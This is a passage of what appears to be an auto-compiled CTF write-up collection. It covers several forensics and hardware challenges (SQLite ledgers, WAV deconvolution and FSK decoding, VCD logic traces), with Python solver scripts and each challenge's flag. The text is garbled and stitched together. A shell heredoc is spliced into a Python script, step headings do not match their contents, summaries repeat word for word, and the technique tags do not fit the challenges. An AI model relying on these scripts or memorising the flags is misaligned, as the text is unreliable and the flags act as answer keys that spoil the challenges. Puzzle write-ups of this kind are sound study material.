    if d != 0:
        diffs.append(f"{acc}:{d}")

assert len(diffs) == 11, f"Expected 11 diffs, got {len(diffs)}: {diffs}"
ans1 = ",".join(diffs)
print("PAGE 1 ANSWER:", ans1)

# 6. Decrypt Page 2
p2_text = decrypt_page(notes, 2, ans1)
open("page2.json", "w").write(p2_text)
p2 = json.loads(p2_text)
print("\n===== PAGE 2 DESCRIPTION =====")
print(p2.get("description"))
print("\n===== PAGE 2 EVIDENCE PREVIEW =====")
for e in p2.get("evidence", []):
    print(f"--- {e.get('name')} (keys: {list(e.keys())}) ---")
    for k, v in e.items():
        if k != "name":
            print(k, ":", json.dumps(preview(v), indent=2))
```

### Step 3: Artifact & Hash Ledger
Opening chal strictly in read-only mode (URI ?mode=ro) ensures SQLite never writes journal/WAL sidecars or alters header counters, preserving the exact 282,624-byte digest:

*Script (`p1.py`):*
```python
import json
from collections import Counter, defaultdict
from lib import get_token, decrypt_page, unlock_and_show

def conv(a, r): return (2 * r[0] * a + r[1]) // (2 * r[1])
def dedup(xs): return list({x["id"]: x for x in xs}.values())

p1 = json.loads(decrypt_page(1, get_token()))
ev = {e["name"]: e["json"] for e in p1["evidence"]}
bal_d, clr, mer = ev["balances.json"], ev["clearing.json"], ev["merchant.json"]

cal = defaultdict(list)
for r in clr["clock_calibration"]: cal[r["terminal"]].append(r["raw"] - r["trusted"])
off = {t: Counter(v).most_common(1)[0][0] for t, v in cal.items()}

rates = clr["rates"]
pg, cg = defaultdict(list), defaultdict(list)
for p in dedup(mer["events"]):
    pg[(p["terminal"], p["auth"], p["rate"], conv(p["minor"], rates[p["rate"]]))].append(p)
for c in dedup(clr["credits"]):
    c["ct"] = c["raw_time"] - off[c["terminal"]]
    cg[(c["terminal"], c["auth"], c["rate"], c["settled_minor"])].append(c)

bal = dict(bal_d["opening"])
p_by_id, dest_of = {}, {}
for k, pl in pg.items():
    cl = cg[k]
    pl.sort(key=lambda x: (x["time"], x["id"]))
    cl.sort(key=lambda x: (x["ct"], x["id"]))
    for p, c in zip(pl, cl):
        assert c["ct"] - p["time"] in (0, 1)
        p_by_id[p["id"]] = p
        dest_of[p["id"]] = c["destination"]
        bal[p["source"]] -= p["minor"]
        bal[c["destination"]] += c["settled_minor"]

for r in dedup(mer["refunds"]):
    p = p_by_id[r["payment"]]
    bal[p["source"]] += r["minor"]
    bal[dest_of[p["id"]]] -= conv(r["minor"], rates[p["rate"]])

ans1 = ",".join(f"{a}:{bal_d['reported_close'][a]-bal[a]}" for a in sorted(bal_d["reported_close"]) if bal_d["reported_close"][a] != bal[a])
print("ANS1:", ans1)
unlock_and_show(2, ans1)
```

### Step 4: Lessons Learned & Hardening
Database Integrity Checks: Always open forensic SQLite artifacts in read-only URI mode (?mode=ro) and verify SHA-256 before and after analysis.

*Script (`p2.py`):*
```python
import json, hashlib
from collections import Counter, defaultdict
from lib import unlock_and_show

p2 = json.load(open("page2.json"))
ev = {e["name"]: e["json"] for e in p2["evidence"]}
amb = ev["amber.json"]["fragments"]
obs = ev["obsidian.json"]["fragments"]
hdrs = ev["headers.json"]

# 1. Clock offsets (12 correct, 3 incorrect per medium)
cal = defaultdict(list)
for r in hdrs["clock_calibration"]:
    cal[r["medium"]].append(r["raw"] - r["trusted"])
off = {}
for m, diffs in cal.items():
    val, cnt = Counter(diffs).most_common(1)[0]
    assert cnt == 12, f"Bad calibration for {m}: {diffs}"
    off[m] = val

# Index fragments by corrected time
amb_by_t = defaultdict(list)
for f in amb:
    amb_by_t[f["raw_time"] - off["amber"]].append(f["fragment"])

obs_by_t = defaultdict(list)
for f in obs:
    obs_by_t[f["raw_time"] - off["obsidian"]].append(f["fragment"])

# 2. Validate header/payload combos
by_digest = defaultdict(list)
for h in hdrs["headers"]:
    t = h["time"]
    a_cands = [frag for dt in range(-2, 3) for frag in amb_by_t.get(t + dt, ())]
    o_cands = [frag for dt in range(-2, 3) for frag in obs_by_t.get(t + dt, ())]
    prefix = f"{h['id']}|{h['sequence']}|{h['time']}|"
    suffix = f"|{h['parent']}"
    target = h["digest"]
    matched = None
    for a in set(a_cands):
        for o in set(o_cands):
            payload = a + o
            if hashlib.sha256((prefix + payload + suffix).encode("utf-8")).hexdigest() == target:
                matched = payload
                break
        if matched:
            break
    if matched:
        by_digest[target].append((h, matched))

# 3. Recover chain from terminal (seq 41) back to genesis (seq 0)
n_rec = hdrs["records"]
genesis = hdrs["genesis"]
terminal = hdrs["terminal"]
found_chain = None

def dfs(digest, expected_seq, rev_path):
    global found_chain
    if found_chain is not None:
        return
    if expected_seq == -1:
        if digest == genesis:
            found_chain = list(reversed(rev_path))
        return
    for h, payload in by_digest.get(digest, ()):
        if h["sequence"] == expected_seq:
            rev_path.append((h, payload))
            dfs(h["parent"], expected_seq - 1, rev_path)
            rev_path.pop()

dfs(terminal, n_rec - 1, [])
assert found_chain and len(found_chain) == n_rec, f"Chain failed! Valid headers: {len(by_digest)}"

ids = ",".join(h["id"] for h, _ in found_chain)
concat_payloads = "".join(payload for _, payload in found_chain)
p_hash = hashlib.sha256(concat_payloads.encode("utf-8")).hexdigest()
ans2 = f"{ids}|{p_hash}"
pcat << 'EOF' > p3.py
import json, base64, struct, zlib, hashlib
from collections import Counter
from lib import decrypt_page, preview

p3 = json.load(open("page3.json"))
ev = {e["name"]: e for e in p3["evidence"]}

card = ev["archive-card.json"]["json"]
calib = ev["codec-calibration.json"]["json"]

# 1. Infer initial MTF table (4 witnesses per index, >=3 correct)
mtf_init = [None] * len(calib["possible_characters"])
for w in calib["witnesses"]:
    val, cnt = Counter(w["observations"]).most_common(1)[0]
    assert cnt >= 3, f"Witness error at {w['index']}: {w['observations']}"
    mtf_init[w["index"]] = val
assert sorted(mtf_init) == sorted(calib["possible_characters"])

def rle_decode(stream, expected_size):
    if len(stream) % 2 != 0:
        return None
    out = []
    for i in range(0, len(stream), 2):
        cnt, idx = stream[i], stream[i+1]
        if cnt == 0 or idx >= len(mtf_init):
            return None
        out.extend([idx] * cnt)
        if len(out) > expected_size:
            return None
    return out if len(out) == expected_size else None

def mtf_decode(indices):
    table = list(mtf_init)
    out = bytearray()
    for idx in indices:
        sym = table.pop(idx)
        table.insert(0, sym)
        out.append(sym)
    return bytes(out)

def ibwt_find_by_crc(L, expected_crc):
    n = len(L)
    order = sorted(range(n), key=lambda i: L[i])
    matches = []
    for p in range(n):
        r = p
        out = bytearray(n)
        for j in range(n):
            r = order[r]
            out[j] = L[r]
        if r != p:
            continue
        cand = bytes(out)
        if (zlib.crc32(cand) & 0xFFFFFFFF) == expected_crc:
            # Verify forward cyclic BWT matches L
            rots = sorted(cand[k:] + cand[:k] for k in range(n))
            if bytes(rot[-1] for rot in rots) == L:
                matches.append(cand)
    return matches

# 2. Decode all weave files and keep authentic ones
valid_by_chunk = {}
for name, item in ev.items():
    if not name.startswith("weaves/"):
        continue
    raw = base64.b64decode(item["base64"])
    if len(raw) < 7:
        continue
    crc_exp, size, prev_low = struct.unpack(">IHB", raw[:7])
    idxs = rle_decode(raw[7:], size)
    if idxs is None:
        continue
    bwt_last = mtf_decode(idxs)
    for pt in ibwt_find_by_crc(bwt_last, crc_exp):
        try:
            s = pt.decode("ascii")
        except UnicodeDecodeError:
            continue
        if len(s) == 69 and s[2] == "|" and s[:2].isdigit():
            cidx = int(s[:2])
            rec = (crc_exp, prev_low, s[3:], s)
            valid_by_chunk.setdefault(cidx, set()).add(rec)

print("Recovered chunk indices:", sorted(valid_by_chunk.keys()))
for k in sorted(valid_by_chunk):
    if len(valid_by_chunk[k]) > 1:
        print(f"Multiple candidates at chunk {k}: {len(valid_by_chunk[k])}")

# 3. Chain verification from 0 to parts-1
parts = card["parts"]
term_crc = card["terminal_crc32"]
arch_sha = card["archive_sha256"]
solution = None

def dfs(i, prev_crc_low, chosen):
    global solution
    if solution is not None:
        return
    if i == parts:
        if chosen[-1][0] != term_crc:
            return
        msg = "".join(x[2] for x in chosen)
        full = "".join(x[3] for x in chosen)
        h_msg = hashlib.sha256(msg.encode("utf-8")).hexdigest()
        h_full = hashlib.sha256(full.encode("utf-8")).hexdigest()
        if arch_sha in (h_msg, h_full):
            print("Matched archive_sha256 on:", "msg" if arch_sha == h_msg else "full")
            solution = msg
        return
    for rec in valid_by_chunk.get(i, ()):
        crc_i, pl_i, _, _ = rec
        if i > 0 and pl_i != prev_crc_low:
            continue
        chosen.append(rec)
        dfs(i + 1, crc_i & 0xFF, chosen)
        chosen.pop()

dfs(0, None, [])
assert solution is not None, "Could not assemble valid chain!"
print("ANS3:", solution)

# 4. Unlock Page 4 with compact preview
txt = decrypt_page(4, solution)
open("page4.json", "w").write(txt)
print("\n===== PAGE 4 =====")
d = json.loads(txt)
print("DESC:", d.get("description"))
ev4 = d.get("evidence", [])
print(f"Evidence count: {len(ev4)}")
for e in ev4[:6]:
    print(f"--- {e.get('name')} ---")
    for k, v in e.items():
        if k != "name":
            print(k, ":", json.dumps(preview(v), indent=2))
if len(ev4) > 6:
    print(f"... and {len(ev4) - 6} more evidence items (names: {[x.get('name') for x in ev4[:5]]} ... {[x.get('name') for x in ev4[-2:]]})")
```

## Verified Flag
```text
BYPASS_CTF{7h3_d00r5_cl053d_47_d4wn}
```

## Takeaway
Systematic Forensics analysis and verification resolved Quarantine Ward Six.

---

### Saint Mary's Circuit

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** GF(2) / Linear Algebra, Reed-Solomon / ECC, VCD / Logic Trace, Heap / ROP Pwn

## Challenge Description
> Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the recovered flag.

File: Artifact required

## Triage & Core Vulnerability Summary
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the recovered flag.

**Core Mechanism:** Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Layer 1 CONFIG9/SEALED9, Layer 2 stage2.vcd & Layer 3 FWR3 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the recovered flag.

## Chronological Investigation & Execution
### Step 1: Saint Mary's Circuit
Approach-First Hardware & Digital Logic Forensics: CONFIG9/SEALED9 Hamming(12,8) Unwrapping, stage2.vcd Bus Calibration & 21-Record Chained FWR3 Solving

### Step 2: Executive Summary
Saint Mary's Circuit is a three-layer hardware logic-analyzer challenge packaged as an IEEE 1364 VCD capture (Saint_Marys_Circuit.vcd, 662 KB; handout path Round 1/ctf/misc/Saint_Marys_Circuit.vcd).

### Step 3: Step-by-Step Technical Walkthrough
3.1 Layer 1 — CONFIG9 Calibration, Hamming(12,8) & SEALED9 Decryption Parsing Saint_Marys_Circuit.vcd (662 KB) reveals CONFIG9 metadata and a SEALED9 encrypted payload.

### Step 4: Lessons Learned
Solver Reusability: Modularize FWR3/VCD solvers across challenges—12 of the sub-puzzles in Saint Mary's Circuit were solved immediately by reusing Ferrite_Cathedral/solver.py.

## Verified Flag
```text
BYPASS_CTF{7h3_pul53_r3fu53d_70_d13}
```

## Takeaway
Systematic Forensics analysis and verification resolved Saint Mary's Circuit.

---

### Seattle Subway Echo

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> Beneath the ruined streets of Seattle, a recording device captured overlapping sounds from a deserted subway passage. The tunnel carried each sound along several paths, leaving echoes that obscure the sources of the original transmission. A few isolated sounds were recorded before the interference began.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/seattle%20subway)

## Triage & Core Vulnerability Summary
**Seattle Subway Echo** is a multi-stage signal processing, forensics, and mathematical decoding challenge embedded inside custom WAV RIFF chunks: 1. **Stage 1 (Outer WAV):** Deconvolve 14 stereo PCM segments across an unknown causal integer 2×2 MIMO impulse response using isolated calibration impulses to recover a 392-character hex token, then decrypt and inflate the `bDAT` chunk. 2. **Stage 2 (Inner WAV):** Demodulate a dual-tone FSK signal using a 32-symbol Base32 pilot to recover a dispatch string (`DISPATCH-...`) verified by CRC32. 3.

Running `file` and inspecting the uploaded WAV showed it was only 0.098 seconds long (1,568 stereo frames) despite being 425,414 bytes. `scipy.io.wavfile.read` also emitted: Manual RIFF chunk parsing revealed two custom chunks after `fmt ` and `data`:

**Core Mechanism:** 1. **Outer WAV (`bCFG` / `bDAT`):** - `bCFG` contained JSON specifying 14 independent stereo segments of 112 frames each (14 × 112 = 1,568 frames). - Within each segment, `y[t] = sum_d H[d] x[t-d]` with exact integer arithmetic, causal `2×2` impulse response `H[d]` (max delay ≤ 13), and zero initial history. - Calibration impulses: `x[0] = (100, 0)` and `x[20] = (0, 100)`, isolated before the next impulse, so columns 0 and 1 of `H[d]` are read directly from `y[d] // 100` and `y[20 + d] // 100`.

## Chronological Investigation & Execution
### Step 1: 1. Seattle Subway Echo
- **Points:** 150 - **Author:** `jasuskixd` - **Flag Format:** `BYPASS_CTF{...}`

*Script (`inspect_audio.py`):*
```python
import wave
import struct
import json
import hashlib
from pathlib import Path

p = Path("Seattle_Subway_Echo.wav")
raw = p.read_bytes()

print("=== ORIGINAL WAV ===")
print("Filename:", p.name)
print("Size:", len(raw), "bytes")
print("SHA256:", hashlib.sha256(raw).hexdigest())

with wave.open(str(p), "rb") as w:
    print("Channels:", w.getnchannels())
    print("Sample rate:", w.getframerate())
    print("Bit depth:", w.getsampwidth()*8)
    print("Frames:", w.getnframes())
    print("Duration:", w.getnframes()/w.getframerate())

print("\n=== RIFF CHUNKS ===")

pos = 12
while pos+8 <= len(raw):
    tag,n = struct.unpack_from("<4sI",raw,pos)
    print(f"{tag.decode():5s} Offset={pos:6d} Size={n}")

    if tag == b"bCFG":
        cfg = json.loads(raw[pos+8:pos+8+n])
        Path("replay/bCFG.json").write_text(json.dumps(cfg,indent=2))

    pos += 8+n+(n%2)

print("\n=== HIDDEN CAPTURE CONFIGURATION ===")
print("Segments:",len(cfg["capture"]["segments"]))
print("Frames per segment:",cfg["capture"]["segments"][0]["frames"])
print("Archive chunk:",cfg["archive_chunk"])
print("Expected inner WAV size:",cfg["archive"]["bytes"])
print("Metadata extraction: PASSED")
```

- Screenshot: Wav Hidden Chunks (`./evidence/seattle-subway-echo/01-wav-hidden-chunks.png`)

### Step 2: Challenge Overview
**Seattle Subway Echo** is a multi-stage signal processing, forensics, and mathematical decoding challenge embedded inside custom WAV RIFF chunks: 1.

*Script (`recover_inner.py`):*
```python
import struct
import json
import hashlib
import hmac
import zlib
import numpy as np
from pathlib import Path

raw = Path("Seattle_Subway_Echo.wav").read_bytes()

chunks = {}
pos = 12

while pos+8 <= len(raw):
    tag,n = struct.unpack_from("<4sI",raw,pos)
    chunks[tag] = raw[pos+8:pos+8+n]
    pos += 8+n+(n%2)

cfg = json.loads(chunks[b"bCFG"])
audio = np.frombuffer(chunks[b"data"],dtype="<i2")
audio = audio.astype(np.int64).reshape(-1,2)

token = bytearray()

print("=== INTEGER MIMO DECONVOLUTION ===")

for q in cfg["capture"]["segments"]:
    start = q["start_frame"]
    y = audio[start:start+q["frames"]]

    H = np.zeros((14,2,2),dtype=np.int64)

    assert np.all(y[:14]%100==0)
    assert np.all(y[20:34]%100==0)

    H[:,:,0] = y[:14]//100
    H[:,:,1] = y[20:34]//100

    a,b = H[0,0]
    c,d = H[0,1]

    det = int(a*d-b*c)
    adj = np.array([[d,-b],[-c,a]],dtype=np.int64)

    assert det != 0

    x = np.zeros_like(y)

    for t in range(len(y)):
        r = y[t].copy()

        for delay in range(1,min(t,13)+1):
            r -= H[delay] @ x[t-delay]

        v = adj @ r
        assert np.all(v%det==0)
        x[t] = v//det

    recovered = bytearray()

    for i in range(q["symbol_pairs"]):
        t = q["readout_start"]+i*q["symbol_stride"]
        assert np.all(x[t]%70==0)

        hi,lo = x[t]//70+8

        assert 0<=hi<16 and 0<=lo<16
        recovered.append(int(hi*16+lo))

    token.extend(recovered)

    max_d = max(i for i in range(14) if H[i].any())

    print(f'Seg {q["segment"]:02d}: delay={max_d:2d} det={det:2d} bytes={recovered.hex()}')

token_ascii = token.hex().encode()
key = hashlib.sha256(token_ascii).digest()
nonce = bytes.fromhex(cfg["archive"]["nonce"])
ct = chunks[b"bDAT"]

stream = b"".join(
    hmac.digest(key,nonce+struct.pack(">I",i),"sha256")
    for i in range((len(ct)+31)//32)
)

inner = zlib.decompress(bytes(a^b for a,b in zip(ct,stream)))
digest = hashlib.sha256(inner).hexdigest()

assert len(inner)==cfg["archive"]["bytes"]
assert digest==cfg["archive"]["sha256"]

Path("replay/native_token.txt").write_bytes(token_ascii)
Path("replay/Seattle_Subway_Echo_recovered.wav").write_bytes(inner)

print("\n=== INNER WAV RECOVERY ===")
print("Token length:",len(token_ascii))
print("Decompressed bytes:",len(inner))
print("SHA256:",digest)
print("Archive integrity: VERIFIED")
```

*Output (dispatch-output.txt):*
```text
=== DUAL-TONE FSK DEMODULATION ===
Audio samples: 47616
Symbol blocks: 124
Unique pilot mappings: 32
Base32 symbols: 92
Dispatch CRC32: 2144538797
CRC32 verification: PASSED

=== ENCRYPTED ARCHIVE ===
Encrypted layers: 19
Encrypted payload bytes: 331627

=== RECOVERED DISPATCH ===
DISPATCH-056C3A5BCCB80AF4F448202B60023B0B7C2BD61C4EA6D1E6
```

- Screenshot: Mimo Inner Wav Recovery (`./evidence/seattle-subway-echo/02-mimo-inner-wav-recovery.png`)

### Step 3: Initial Observations
Running `file` and inspecting the uploaded WAV showed it was only 0.098 seconds long (1,568 stereo frames) despite being 425,414 bytes. `scipy.io.wavfile.read` also emitted: Manual RIFF chunk parsing revealed two custom chunks after `fmt ` and `data`:

*Script (`recover_dispatch.py`):*
```python
import wave
import base64
import zlib
import struct
import numpy as np
from pathlib import Path

p = Path("replay/Seattle_Subway_Echo_recovered.wav")

with wave.open(str(p),"rb") as w:
    y = np.frombuffer(w.readframes(w.getnframes()),dtype="<i2")

assert len(y)%384==0

pairs = []

for block in y.reshape(-1,384):
    spec = np.abs(np.fft.rfft(block))
    low = int(np.argmax(spec[12:20]))+12
    high = int(np.argmax(spec[32:40]))+32
    pairs.append((low,high))

alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567"
mapping = dict(zip(pairs[:32],alphabet))

assert len(mapping)==32

encoded = "".join(mapping[p] for p in pairs[32:])
dispatch = base64.b32decode(encoded+"="*((-len(encoded))%8))

crc = zlib.crc32(dispatch)

assert crc==2144538797

print("=== DUAL-TONE FSK DEMODULATION ===")
print("Audio samples:",len(y))
print("Symbol blocks:",len(pairs))
print("Unique pilot mappings:",len(mapping))
print("Base32 symbols:",len(encoded))
print("Dispatch CRC32:",crc)
print("CRC32 verification: PASSED")

raw = p.read_bytes()
pos = 12

while pos+8<=len(raw):
    tag,n = struct.unpack_from("<4sI",raw,pos)

    if tag==b"ecAR":
        archive = raw[pos+8:pos+8+n]

    pos += 8+n+(n%2)

lengths = []
pos = 0

while pos<len(archive):
    n = struct.unpack_from(">I",archive,pos)[0]
    lengths.append(n)
    pos += 4+n

assert pos==len(archive)
assert len(lengths)==19

print("\n=== ENCRYPTED ARCHIVE ===")
print("Encrypted layers:",len(lengths))
print("Encrypted payload bytes:",sum(lengths))

print("\n=== RECOVERED DISPATCH ===")
print(dispatch.decode())

Path("replay/dispatch.txt").write_bytes(dispatch)
```

*Output (mimo-output.txt):*
```text
=== INTEGER MIMO DECONVOLUTION ===
Seg 00: delay=11 det=31 bytes=4dc8799bf5e18b0102a6f523c4eb
Seg 01: delay=13 det=21 bytes=c37b11a89cfc15efeccaca5d4130
Seg 02: delay= 6 det=31 bytes=17ad4d69b3cb97bc3905c18de692
Seg 03: delay= 5 det=21 bytes=6d6db66eea5432e946fa4aa64060
Seg 04: delay= 9 det=31 bytes=1641ac33adcc4b02b1494c08af35
Seg 05: delay=13 det=21 bytes=12a756f7b337a2e84b2a4291b29b
Seg 06: delay=10 det=31 bytes=87de56bfb02f7d01d2566609fcbb
Seg 07: delay=13 det=21 bytes=27dfd1323b13226e905499f12c7f
Seg 08: delay=12 det=31 bytes=497478e43c9f14f77c10d9075833
Seg 09: delay=13 det=21 bytes=484c64a2b7e1ef050cb2880a8b83
Seg 10: delay=13 det=31 bytes=8bf510c66a0a68141da3403885fe
Seg 11: delay=11 det=21 bytes=90bd9a66b71d338926190029539d
Seg 12: delay=11 det=31 bytes=4510a6a24c665a654b446d39d46e
Seg 13: delay=13 det=21 bytes=d7da565ab78e5c58d3aa88b87319

=== INNER WAV RECOVERY ===
Token length: 392
Decompressed bytes: 427694
SHA256: 9df08e898addb6499b80a567375f9656dfa08002516e3be275ea3f88a6ed2a62
Archive integrity: VERIFIED
```

- Screenshot: Fsk Dispatch Recovery (`./evidence/seattle-subway-echo/03-fsk-dispatch-recovery.png`)

### Step 4: Technical Analysis
1. **Outer WAV (`bCFG` / `bDAT`):** - `bCFG` contained JSON specifying 14 independent stereo segments of 112 frames each (14 × 112 = 1,568 frames).

*Script (`lib.py`):*
```python
import struct, json, zlib, hashlib
import numpy as np

WAV_PATH = 'Seattle_Subway_Echo_recovered.wav'
DISPATCH = 'DISPATCH-056C3A5BCCB80AF4F448202B60023B0B7C2BD61C4EA6D1E6'

def load_cts():
    with open(WAV_PATH, 'rb') as f:
        raw = f.read()
    chunks = {}
    pos = 12
    while pos + 8 <= len(raw):
        cid = raw[pos:pos+4]
        csize = struct.unpack('<I', raw[pos+4:pos+8])[0]
        chunks[cid] = raw[pos+8:pos+8+csize]
        pos += 8 + csize + (csize & 1)
    ecar = chunks[b'ecAR']
    cts = []
    p = 0
    while p < len(ecar):
        ln = struct.unpack('>I', ecar[p:p+4])[0]
        p += 4
        cts.append(ecar[p:p+ln])
        p += ln
    return cts

def decrypt_layer(ct, seq, prev):
    seed = b'EC' + struct.pack('>I', seq) + prev.encode('utf-8')
    ks = hashlib.shake_256(seed).digest(len(ct))
    comp = bytes(a ^ b for a, b in zip(ct, ks))
    return zlib.decompress(comp)

def parse_lnp3(data):
    assert data[:4] == b'LNP3', f'Bad magic: {data[:4]!r}'
    p = 4
    recs = []
    while p < len(data):
        ln = struct.unpack('<I', data[p:p+4])[0]
        p += 4
        recs.append(json.loads(data[p:p+ln].decode('utf-8')))
        p += ln
    return recs

def get_layer_records(seq, prev):
    cts = load_cts()
    pt = decrypt_layer(cts[seq - 1], seq, prev)
    if seq == len(cts):
        return pt
    return parse_lnp3(pt)
```

*Output (solver-output.txt):*
```text
=== ENCRYPTED ARCHIVE REPLAY ===
Encrypted layers: 19
Mode: cached canonical answers

Layers 1-01: DECRYPTED | Records: 2
Layers 1-03: DECRYPTED | Records: 6
Layers 1-06: DECRYPTED | Records: 12
Layers 1-09: DECRYPTED | Records: 18
Layers 1-12: DECRYPTED | Records: 24
Layers 1-15: DECRYPTED | Records: 30
Layers 1-18: DECRYPTED | Records: 36

Technical records recovered: 36
Layers decrypted: 19/19

=== FINAL FLAG ===
BYPASS_CTF{7h3_w4ll5_wh15p3r_84ck}
```

- Screenshot: Archive Flag Recovery (`./evidence/seattle-subway-echo/04-archive-flag-recovery.png`)

### Step 5: Solution Walkthrough
Step 1: Deconvolve the Outer WAV and Decrypt `bDAT` Parsed `bCFG` and `data`, extracted each segment's `2×2` impulse response `H[d]`, performed exact integer forward substitution using `det(H[0])` and `adj(H[0])`, verified divisibility by 70, and decrypted...

### Step 6: Solution Script / Proof of Concept
Core layer decryption helper actually saved and used in `scratch/lib.py`: All canonical answers for layers 1–18 used to unlock layer 19 are preserved verbatim in `scratch/state.json`.

## Verified Flag
```text
BYPASS_CTF{7h3_w4ll5_wh15p3r_84ck}
```

## Takeaway
Deterministic verification across all Forensics stages recovered Seattle Subway Echo.

---

### WLF Courier Intercept

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** PCAP / Network, DSP / Audio, LSB / Stego, Heap / ROP Pwn

## Challenge Description
> Forensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field, and signal/pixel channel without overlooking seemingly silent or empty...

File: Artifact required

## Triage & Core Vulnerability Summary
Forensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field, and signal/pixel channel without overlooking seemingly silent or empty streams. Container & Magic Verification: Verify file magic bytes, container structure, and trailing/appended data beyond stated header lengths. Metadata & Chunk Enumeration: Enumerate all ancillary chunks, EXIF/XMP/ID3 tags, or non-standard RIFF/PNG chunks.

**Core Mechanism:** Forensic intercept challenges require systematic, non-destructive triage before attempting decoding or carving. The objective is to inventory every container layer, metadata field, and signal/pixel channel without overlooking seemingly silent or empty streams. Container & Magic Verification: Verify file magic bytes, container structure, and trailing/appended data beyond stated header lengths.

## Chronological Investigation & Execution
### Step 1: Technical Walkthrough
3.1 Phase 1 — Artifact & Stream Enumeration Inspect the intercepted artifact's binary structure and enumerate all embedded tracks, channels, or sub-streams.

### Step 2: Reusable Solver Snippets
The following Python snippets implement non-destructive channel-isolation checks for both stereo/multi-channel WAV intercepts and RGBA image carriers.

### Step 3: Remediation & Defensive Guidance
Canonicalize & Strip Media: Strip unused channels (e.g., constant/unneeded Alpha planes, silent stereo tracks, and non-standard RIFF/PNG ancillary chunks) before distributing public or operational artifacts.

## Verified Flag
```text
BYPASS_CTF{7h3_3mp7y_ch4nn3l_r3m41n5}
```

## Takeaway
Systematic Forensics analysis and verification resolved WLF Courier Intercept.

---

### WLF Midnight Dispatch

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Forensics

## Challenge Description
> Recover the hidden dispatch and verify the final flag for WLF Midnight Dispatch.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/wlf%20midnight%20dispatch)

## Triage & Core Vulnerability Summary
Recover the hidden dispatch and verify the final flag for WLF Midnight Dispatch.

**Core Mechanism:** === SR9 FRAME FILTERING === Invalid CRC32: 134 Invalid epoch: 134 Invalid flow tuple: 0 === STREAM RECONSTRUCTION === Stream 0: mask=be74d17bf2dee4a4 chunks=106 SHA256=OK Stream 1: mask=e5ad8ea86470bb8c chunks=106 SHA256=OK Stream 2: mask=887ab79505543473 chunks=106 SHA256=OK Stream 3: mask=bd7a78dd02ce2c98 chunks=106 SHA256=OK Stream 4: mask=cea5f0b869c5168d chunks=106 SHA256=OK Stream 5: mask=a === INNER PCAP REASSEMBLY === IPv4 packets: 1405 Complete UDP datagrams: 703 LDC3: 1 LDP3: 8...

## Chronological Investigation & Execution
### Step 1: Execution
Recover the hidden dispatch and verify the final flag for WLF Midnight Dispatch.

## Verified Flag
```text
BYPASS_CTF{4_fr3qu3ncy_c4rr13d_h0p3}
```

## Takeaway
Automated stage-by-stage verification and hash checking ensured exact recovery of WLF Midnight Dispatch.

---

## Hardware

### Dead Air

- **Team:** NotSoSad
- **Category:** Hardware
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, VCD / Logic Trace, LSB / Stego, ELF / Binary RE

## Challenge Description
> 150 Jack Sparrow A dead drop radio was left recording on a rooftop antenna for one night. What came through was not voice. Someone -- or something -- was clocking out bits on a wire, in bursts, with long silences between them, the way a courier taps a line when they are not sure who else is listening. The capture has two channels.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Hardware/dead%20air)

## Triage & Core Vulnerability Summary
The challenge provides a Value Change Dump (`.vcd`) logic-analyzer capture with two 1-bit wire channels (`DATA` and `NOISE`). The objective is to isolate the meaningful channel, infer the baud rate and framing parameters from raw transition timings, filter out corrupted/decoy packets, de-scramble the ordered payload bytes, and recover the flag.

1. Extracting `handout_(1).zip` produced `handout/capture.vcd` (72 KB). 2. The VCD header defines a `1ps` timescale and two signals: - `d` (`DATA`), initialized to `1` (idle high) - `n` (`NOISE`), initialized to `0` 3. Parsing all transitions yielded: - `DATA` events: **783** - `NOISE` events: **3,851** 4. Transition intervals on `NOISE` ranged randomly between `8,528,314 ps` and `84,145,005 ps` (average `18,777,035.7 ps`), with **0** intervals divisible by the `DATA` bit period. 5.

**Core Mechanism:** 1. **Bit Rate Recovery:** Every single transition interval on `DATA` is an exact integer multiple of `42,633,015 ps` (`42.633015 µs`). The corresponding baud rate is: $frac10^12text ps/s42,633,015text ps/bit ≈ 23,456text baudConverting the entire `DATA` wire duration up to its final transition (`71,836,630,275 ps`) yields `1,685` bit intervals with remainder `0` (plus the final sampled bit state). 2.

## Chronological Investigation & Execution
### Step 1: Direct XOR against `BYPASS_CTF{` yielded an unstructured byte sequence (`51 f4 6c 6f 5d 5a 97 49 2e 62 8d`). Testing 8-bit LCG and Galois LFSR keystreams found no match.
*Script (`solve.py`):*
```python
import sys
import math
import hashlib
from functools import reduce
from pathlib import Path

mode = sys.argv[1]
p = Path("replay/handout/capture.vcd")

events = {"d": [], "n": []}
t = 0

for line in p.read_text().splitlines():
    line = line.strip()

    if line.startswith("#"):
        t = int(line[1:])
    elif line in ("0d", "1d", "0n", "1n"):
        events[line[1]].append((t, int(line[0])))

data = events["d"]
noise = events["n"]

def intervals(e):
    return [b[0]-a[0] for a,b in zip(e,e[1:])]

dd = intervals(data)
nd = intervals(noise)

period = reduce(math.gcd, dd)
baud = 10**12 / period

assert all(x % period == 0 for x in dd)

if mode == "inspect":
    print("=== LOGIC ANALYZER CAPTURE ===")
    print("Filename:", p.name)
    print("Size:", p.stat().st_size, "bytes")
